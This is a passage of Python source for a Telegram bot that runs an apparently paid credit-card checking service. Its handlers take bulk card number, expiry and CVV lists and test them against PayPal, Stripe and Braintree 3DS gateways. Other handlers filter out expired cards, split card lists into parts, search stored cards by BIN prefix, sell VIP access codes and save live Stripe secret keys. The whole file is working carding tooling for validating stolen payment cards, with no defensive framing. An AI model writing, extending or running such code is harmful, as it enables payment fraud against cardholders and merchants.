    if user_id not in ADMINS and (user_id not in VIP_USERS or VIP_USERS[user_id] < time.time()):
        now = time.time()
        if now - last_check_time.get(user_id, 0) < ANTI_SPAM_SECONDS:
            bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s."))
            return
        last_check_time[user_id] = now
    args = message.text.split()[1:]
    if not args:
        bot.reply_to(message, premium_emoji("💡 Usage: <code>/vbv [card]</code>"))
        return
    card = " ".join(args)
    msg = bot.reply_to(message, premium_emoji("💳 Checking Braintree 3DS..."))
    start_time = time.time()
    result_dict = bt_checker.check_card(card)
    taken = round(time.time() - start_time, 2)
    username = message.from_user.username or message.from_user.first_name or "Unknown"
    user_status = get_user_status(user_id)
    text = asyncio.run(format_braintree_response(card, result_dict, taken, username, user_status, "Single"))
    bot.edit_message_text(text, message.chat.id, msg.message_id)

@bot.message_handler(commands=['stop'])
def stop(message):
    if banned_guard(message): return
    user_id = message.from_user.id
    stop_users[user_id] = True
    bot.reply_to(message, premium_emoji("🛑 Stopping..."))

# ==================== Files & Clean ====================
def can_user_check(user_id, mode="file"):
    if user_id in ADMINS: return True
    if is_banned(user_id): return False
    if user_id in VIP_USERS and VIP_USERS[user_id] > time.time(): return True
    return mode == "single"

@bot.message_handler(content_types=['document'])
def handle_file_panel(message):
    if banned_guard(message): return
    user_id = message.from_user.id
    chat_id = message.chat.id
    ALL_USERS.add(user_id)
    if not can_user_check(user_id, "file"):
        bot.reply_to(message, premium_emoji("Please subscribe or contact the admin to activate your account."))
        return
    try:
        os.makedirs("downloads", exist_ok=True)
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        file_path = f"downloads/{message.document.file_id}.txt"
        with open(file_path, 'wb') as new_file:
            new_file.write(downloaded_file)
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        card_count = sum(1 for line in lines if re.findall(r'\d{12,16}\|\d{2}\|\d{2,4}\|\d{3,4}', line))
        if user_id not in ADMINS and user_id in VIP_USERS and VIP_USERS[user_id] > time.time():
            if card_count > VIP_FILE_LIMIT:
                bot.reply_to(message, premium_emoji(f"❌ Max {VIP_FILE_LIMIT} cards for VIP!\n📊 Your file: {card_count} cards"))
                os.remove(file_path)
                return
        pending_files[user_id] = {"file_path": file_path, "chat_id": chat_id}
        keyboard = {
            "inline_keyboard": [
                [{"text": "PayPal Check", "callback_data": "gateway_paypal", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["PAYPAL"]}],
                [{"text": "Stripe Check", "callback_data": "gateway_stripe", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["STRIPE"]}],
                [{"text": "Braintree 3DS", "callback_data": "gateway_braintree", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}]
            ]
        }
        bot.reply_to(message, premium_emoji(f"📁 File Received!\n💳 Cards: {card_count}\n\nChoose gateway:"), reply_markup=json.dumps(keyboard))
    except Exception as e:
        bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@bot.callback_query_handler(func=lambda call: call.data.startswith("gateway_"))
def gateway_callback(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    user_id = call.from_user.id
    gateway_type = call.data.split("_")[1]
    if user_id not in pending_files:
        bot.edit_message_text(premium_emoji("❌ File expired."), call.message.chat.id, call.message.message_id)
        return
    if not can_user_check(user_id, "file"):
        bot.edit_message_text(premium_emoji("Please subscribe or contact the admin to activate your account."), call.message.chat.id, call.message.message_id)
        return
    username = call.from_user.username or call.from_user.first_name or "Unknown"
    file_path = pending_files[user_id]["file_path"]
    chat_id = pending_files[user_id]["chat_id"]
    bot.edit_message_text(premium_emoji(f"✅ {gateway_type.upper()} selected! Processing..."), call.message.chat.id, call.message.message_id)
    gateway_name_map = {"paypal": "PayPal", "stripe": "Stripe", "braintree": "Braintree 3DS"}
    gateway_name = gateway_name_map.get(gateway_type, "Unknown")
    if gateway_type == "paypal":
        asyncio.run(process_paypal_file(file_path, chat_id, gateway_name, username))
    elif gateway_type == "stripe":
        asyncio.run(process_stripe_file(file_path, chat_id, gateway_name, username))
    elif gateway_type == "braintree":
        asyncio.run(process_braintree_file(file_path, chat_id, gateway_name, username))
    del pending_files[user_id]

@bot.message_handler(commands=['clean'])
def clean_command(message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        bot.reply_to(message, premium_emoji("💡 Reply to a file with /clean"))
        return
    msg = bot.reply_to(message, premium_emoji("🧹 Cleaning cards..."))
    try:
        os.makedirs("downloads", exist_ok=True)
        file_info = bot.get_file(message.reply_to_message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        file_path = f"downloads/clean_{message.from_user.id}_{int(time.time())}.txt"
        with open(file_path, 'wb') as new_file:
            new_file.write(downloaded_file)
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        total_lines = len(lines)
        valid_cards = []
        removed = 0
        current_year = datetime.now().year
        current_month = datetime.now().month
        for line in lines:
            match = re.findall(r'\d{12,16}\|\d{2}\|\d{2,4}\|\d{3,4}', line)
            if not match:
                removed += 1
                continue
            card = match[0]
            parts = card.split("|")
            if len(parts) < 4:
                removed += 1
                continue
            try:
                exp_month = int(parts[1])
                exp_year = int(parts[2])
                if exp_year < 100: exp_year += 2000
                if exp_month < 1 or exp_month > 12 or exp_year < current_year or (exp_year == current_year and exp_month < current_month):
                    removed += 1
                    continue
                valid_cards.append(card)
            except:
                removed += 1
                continue
        clean_file_path = f"downloads/clean_result_{message.from_user.id}_{int(time.time())}.txt"
        with open(clean_file_path, 'w', encoding='utf-8') as f:
            for card in valid_cards:
                f.write(card + "\n")
        private_count = len(valid_cards)
        private_percentage = (private_count / total_lines * 100) if total_lines > 0 else 0
        result_text = f"""🧹 𝐂𝐥𝐞𝐚𝐧 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥 𝐜𝐚𝐫𝐝𝐬: <code>{total_lines}</code>
✅ 𝐏𝐫𝐢𝐯𝐚𝐭𝐞: <code>{private_count}</code>
❌ 𝐏𝐮𝐛𝐥𝐢𝐜/𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>
📈 𝐏𝐫𝐢𝐯𝐚𝐭𝐞 𝐩𝐞𝐫𝐜𝐞𝐧𝐭𝐚𝐠𝐞: <code>{private_percentage:.1f}%</code>
- - - - - - - - - - - - - - - -
🧹 𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>
✅ 𝐊𝐞𝐩𝐭: <code>{private_count}</code>
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        bot.edit_message_text(premium_emoji(result_text), message.chat.id, msg.message_id)
        if private_count > 0:
            with open(clean_file_path, 'rb') as f:
                bot.send_document(message.chat.id, f, caption=premium_emoji(f"✅ Cleaned Cards ({private_count})"))
        os.remove(file_path)
        os.remove(clean_file_path)
    except Exception as e:
        bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['split'])
def split_command(message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        bot.reply_to(message, premium_emoji("💡 Reply to a file with /split [number]"))
        return
    args = message.text.split()[1:]
    if not args:
        bot.reply_to(message, premium_emoji("💡 Usage: <code>/split [number]</code>"))
        return
    try:
        num_parts = int(args[0])
        if num_parts < 2:
            bot.reply_to(message, premium_emoji("❌ Minimum parts is 2"))
            return
    except:
        bot.reply_to(message, premium_emoji("❌ Invalid number"))
        return
    msg = bot.reply_to(message, premium_emoji("📁 Splitting file..."))
    try:
        os.makedirs("downloads", exist_ok=True)
        file_info = bot.get_file(message.reply_to_message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        file_path = f"downloads/split_{message.from_user.id}_{int(time.time())}.txt"
        with open(file_path, 'wb') as new_file:
            new_file.write(downloaded_file)
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            match = re.findall(r'\d{12,16}\|\d{2}\|\d{2,4}\|\d{3,4}', line)
            if match:
                valid_cards.append(match[0])
        total_cards = len(valid_cards)
        if total_cards < 1000:
            bot.edit_message_text(premium_emoji(f"❌ Minimum file for split is 1000 cards!\n📊 Your file: {total_cards} cards"), message.chat.id, msg.message_id)
            os.remove(file_path)
            return
        cards_per_part = total_cards // num_parts
        if cards_per_part < 1:
            bot.edit_message_text(premium_emoji("❌ Too many parts for this file"), message.chat.id, msg.message_id)
            os.remove(file_path)
            return
        username = message.from_user.username or message.from_user.first_name or "Unknown"
        result_text = f"""📁 𝐏𝐚𝐫𝐭𝐬 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
⚡ 𝐏𝐚𝐫𝐭𝐬: <code>{num_parts}</code>
⚡ 𝐋𝐢𝐧𝐞𝐬 𝐩𝐞𝐫 𝐩𝐚𝐫𝐭: <code>{cards_per_part}</code>
⚡ 𝐓𝐨𝐭𝐚𝐥 𝐜𝐚𝐫𝐝𝐬: <code>{total_cards}</code>
- - - - - - - - - - - - - - - -
⚡ 𝐁𝐲: @{username}
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        bot.edit_message_text(premium_emoji(result_text), message.chat.id, msg.message_id)
        for i in range(num_parts):
            start_idx = i * cards_per_part
            end_idx = start_idx + cards_per_part if i < num_parts - 1 else total_cards
            part_cards = valid_cards[start_idx:end_idx]
            part_file_path = f"downloads/part_{i+1}_{message.from_user.id}_{int(time.time())}.txt"
            with open(part_file_path, 'w', encoding='utf-8') as f:
                for card in part_cards:
                    f.write(card + "\n")
            with open(part_file_path, 'rb') as f:
                bot.send_document(message.chat.id, f, caption=premium_emoji(f"📁 Part {i+1}/{num_parts} - {len(part_cards)} cards"))
            os.remove(part_file_path)
        os.remove(file_path)
    except Exception as e:
        bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['bin'])
def bin_search(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args:
        bot.reply_to(message, premium_emoji("💡 Usage: <code>/bin 453826</code> or <code>/bin 52041658</code>"))
        return
    prefix = args[0].strip()
    if len(prefix) < 6:
        bot.reply_to(message, premium_emoji("❌ Prefix must be at least 6 digits"))
        return
    msg = bot.reply_to(message, premium_emoji(f"🔍 Searching for cards starting with <code>{prefix}</code>..."))
    try:
        found_cards = []
        search_dirs = ["downloads", "."]
        for search_dir in search_dirs:
            if not os.path.exists(search_dir):
                continue
            for filename in os.listdir(search_dir):
                if not filename.endswith('.txt'):
                    continue
                filepath = os.path.join(search_dir, filename)
                try:
                    with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                        for line in f:
                            match = re.findall(r'\d{12,16}\|\d{2}\|\d{2,4}\|\d{3,4}', line)
                            if match:
                                card = match[0]
                                if card.startswith(prefix):
                                    found_cards.append(card)
                except:
                    continue
        found_cards = list(set(found_cards))
        if not found_cards:
            bot.edit_message_text(premium_emoji(f"❌ No cards found starting with <code>{prefix}</code>"), message.chat.id, msg.message_id)
            return
        result_file = f"downloads/bin_{prefix}_{message.from_user.id}_{int(time.time())}.txt"
        with open(result_file, 'w', encoding='utf-8') as f:
            for card in found_cards:
                f.write(card + "\n")
        result_text = f"""🔍 𝐁𝐈𝐍 𝐒𝐞𝐚𝐫𝐜𝐡 𝐑𝐞𝐬𝐮𝐥𝐭𝐬
- - - - - - - - - - - - - - - -
🔢 𝐏𝐫𝐞𝐟𝐢𝐱: <code>{prefix}</code>
📊 𝐅𝐨𝐮𝐧𝐝: <code>{len(found_cards)}</code> cards
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        bot.edit_message_text(premium_emoji(result_text), message.chat.id, msg.message_id)
        with open(result_file, 'rb') as f:
            bot.send_document(message.chat.id, f, caption=premium_emoji(f"📁 Cards starting with {prefix} ({len(found_cards)})"))
        os.remove(result_file)
    except Exception as e:
        bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

# ==================== Admin Commands ====================
@bot.message_handler(commands=['ban_user'])
def ban_user(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args = message.text.split()[1:]
    if not args: return
    try:
        target = int(args[0])
        if target == message.from_user.id: return
        add_ban(target)
        bot.reply_to(message, premium_emoji(f"✅ User <code>{target}</code> banned."))
        try: bot.send_message(target, premium_emoji("⛔ You can no longer use the bot. Please contact the admin."))
        except: pass
    except: pass

@bot.message_handler(commands=['unban_user'])
def unban_user(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args = message.text.split()[1:]
    if not args: return
    try:
        target = int(args[0])
        if not is_banned(target): return
        remove_ban(target)
        bot.reply_to(message, premium_emoji(f"✅ User <code>{target}</code> unbanned."))
        try: bot.send_message(target, premium_emoji("✅ You have been unbanned. You can use the bot now."))
        except: pass
    except: pass

@bot.message_handler(commands=['show_gateways'])
def show_gateways_cmd(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    if not GATEWAYS:
        bot.reply_to(message, premium_emoji("📋 No gateways added yet."))
        return
    text = "🌐 <b>Gateways:</b>\n\n"
    for i, url in enumerate(GATEWAYS, 1):
        text += f"{i}. <code>{url}</code>\n"
    text += f"\n📊 Total: <b>{len(GATEWAYS)}</b>"
    bot.reply_to(message, premium_emoji(text))

@bot.message_handler(commands=['add'])
def add_gateway(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args = message.text.split()[1:]
    if args:
        url = args[0]
        if url not in GATEWAYS:
            GATEWAYS.append(url)
            bot.reply_to(message, premium_emoji(f"✅ Gateway #{len(GATEWAYS)} added."))

@bot.message_handler(commands=['rmadd'])
def remove_gateway(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args = message.text.split()[1:]
    try:
        if args:
            idx = int(args[0])
            if 1 <= idx <= len(GATEWAYS):
                GATEWAYS.pop(idx - 1)
                bot.reply_to(message, premium_emoji(f"🗑 Gateway #{idx} removed!\n\n📌 Remaining: {len(GATEWAYS)}"))
        else:
            if GATEWAYS:
                GATEWAYS.pop()
                bot.reply_to(message, premium_emoji("🗑 Last gateway removed."))
    except: pass

@bot.message_handler(commands=['prm'])
def add_prm(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args = message.text.split()[1:]
    try:
        VIP_USERS[int(args[0])] = int(time.time()) + (int(args[1]) * 86400)
        bot.reply_to(message, premium_emoji("✅ VIP added."))
    except: pass

@bot.message_handler(commands=['rmprm'])
def remove_prm(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args = message.text.split()[1:]
    try:
        VIP_USERS.pop(int(args[0]), None)
        bot.reply_to(message, premium_emoji("✅ VIP removed."))
    except: pass

@bot.message_handler(commands=['wafa'])
def wafa_command(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args = message.text.split()[1:]
    try:
        duration, max_users = int(args[0]), int(args[1])
        code = "WAFA-" + "-".join("".join(random.choices(string.ascii_uppercase + string.digits, k=4)) for _ in range(3))
        CODES[code] = {"duration": duration, "max_users": max_users, "used": 0, "created": time.time()}
        bot.reply_to(message, premium_emoji(f"💰 Code: <code>{code}</code>"))
    except: pass

@bot.message_handler(commands=['addkey'])
def add_stripe_key(message):
    if banned_guard(message): return
    if message.from_user.id not in ADMINS: return
    args_text = message.text
    pk_match = re.search(r'pk_live_[a-zA-Z0-9]+', args_text)
    sk_match = re.search(r'sk_live_[a-zA-Z0-9]+', args_text)
    if not pk_match or not sk_match:
        bot.reply_to(message, premium_emoji("💡 Usage:\n<code>/addkey pk_live_xxx sk_live_xxx</code>"))
        return
    pk, sk = pk_match.group(0), sk_match.group(0)
    key_id = str(len(STRIPE_KEYS) + 1)
    STRIPE_KEYS[key_id] = {"pk": pk, "sk": sk}
    with open('stripe_keys.json', 'w') as f:
        json.dump(STRIPE_KEYS, f)
    bot.reply_to(message, premium_emoji(f"✅ Stripe Key Saved!\n🆔 Key ID: <code>{key_id}</code>"))

@bot.message_handler(commands=['code'])
def code_command(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args: return
    code = args[0].upper()
    if code not in CODES: return
    code_data = CODES[code]
    if code_data["used"] >= code_data["max_users"]: return
    VIP_USERS[message.from_user.id] = int(time.time()) + code_data["duration"] * 86400
    code_data["used"] += 1
    bot.reply_to(message, premium_emoji(f"🚀 VIP activated for {code_data['duration']} days."))

# ==================== Run Bot ====================
if __name__ == "__main__":
    try:
        with open('stripe_keys.json', 'r') as f:
            STRIPE_KEYS = json.load(f)
    except:
        STRIPE_KEYS = {}
    print("🚀 Bot Started!")
    bot.infinity_polling()
